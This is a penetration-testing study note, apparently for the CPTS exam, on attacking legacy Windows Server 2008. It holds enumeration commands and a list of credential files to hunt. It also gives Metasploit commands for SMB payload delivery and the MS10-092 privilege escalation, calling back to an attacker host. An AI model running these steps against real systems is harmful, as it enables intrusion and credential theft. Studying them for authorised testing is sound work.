---
tags:
  - cpts
  - penetration-testing
  - windows-server-2008-exploitation

date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# Windows Server 2008 Exploitation

> **🎯 Objective:** Understand the vulnerabilities and exploitation techniques for legacy Windows Server 2008 systems.

---

## 📋 Overview

**Windows Server 2008/2008 R2** reached end-of-life on January 14, 2020. These systems are commonly found in medical settings, universities, and government offices running mission-critical applications. They present significant privilege escalation opportunities through missing patches and kernel exploits.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
wmic qfe
systeminfo
```

### Service-Specific Enumeration
```powershell
Set-ExecutionPolicy bypass -Scope process
cd C:\Tools\
Import-Module .\Sherlock.ps1
Find-AllVulns
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Missing critical security patches (KB2533552) | System compromise, data exfiltration | High |
| Task Scheduler XML vulnerability (MS10-092) | Privilege escalation to SYSTEM | Critical |
| ClientCopyImage Win32k vulnerability (MS15-051) | Code execution on vulnerable systems | Medium |
| Secondary Logon Handle vulnerability (MS16-032) | Privilege escalation to SYSTEM | High |

### Misconfiguration Checklist
- [ ] Missing security patches
- [ ] Task Scheduler XML vulnerabilities
- [ ] ClientCopyImage Win32k vulnerabilities
- [ ] Secondary Logon Handle vulnerabilities

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Metasploit SMB Delivery Module
```bash
sudo msfconsole -q
use exploit/windows/smb/smb_delivery
set LHOST <attacker_ip>
set SRVHOST <attacker_ip>
target 0
exploit
```

### Attack Vector 2: MS10-092 Task Scheduler Exploit
```bash
use exploit/windows/local/ms10_092_schelevator
set SESSION 1
set LHOST <attacker_ip>
set LPORT 4443
exploit
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
meterpreter > getpid
meterpreter > ps
meterpreter > migrate <64bit_process_pid>
```

### Persistence & Lateral Movement
```bash
# Background session:
bg
```

---

## 🗺️ Exam Mental Model

```text
Windows Server 2008 Exploitation
├── Initial Reconnaissance
│   ├── wmic qfe
│   └── systeminfo
├── Vulnerability Assessment
│   └── Sherlock.ps1
└── Privilege Escalation
    ├── Metasploit SMB Delivery Module
    │   └── exploit/windows/smb/smb_delivery
    └── MS10-092 Task Scheduler Exploit
        └── exploit/windows/local/ms10_092_schelevator
```

> [!SUCCESS] Windows Server 2008 Rule of Thumb
> Always check for missing security patches and outdated systems.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Metasploit SMB Delivery Module usage | Monitor for rundll32.exe with UNC paths | Apply all available security patches |
| MS10-092 Task Scheduler exploit | Monitor for unusual scheduled task creation/deletion | Implement network segmentation/isolation |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Windows Server 2008 lacks modern security features and is highly vulnerable.
> 2. Patch enumeration reveals missing critical security updates.
> 3. Sherlock provides comprehensive vulnerability assessment for legacy systems.
> 4. MS10-092 Task Scheduler exploit is reliable for privilege escalation.
> 5. Process migration to 64-bit required for some exploits.
> 6. Business context critical when dealing with legacy systems.
> 7. Multiple escalation vectors available on unpatched systems.

---

## 🔗 Related Topics

- [[Windows Server Security]]
- [[Metasploit Exploitation Techniques]]
- [[Legacy System Penetration Testing]]

---

## 🧪 Practice

- [ ] HTB Room: Windows Server 2008 R2
- [ ] CTF Challenge: Legacy Systems Vulnerabilities
- [ ] Reproduce exploit manually without tools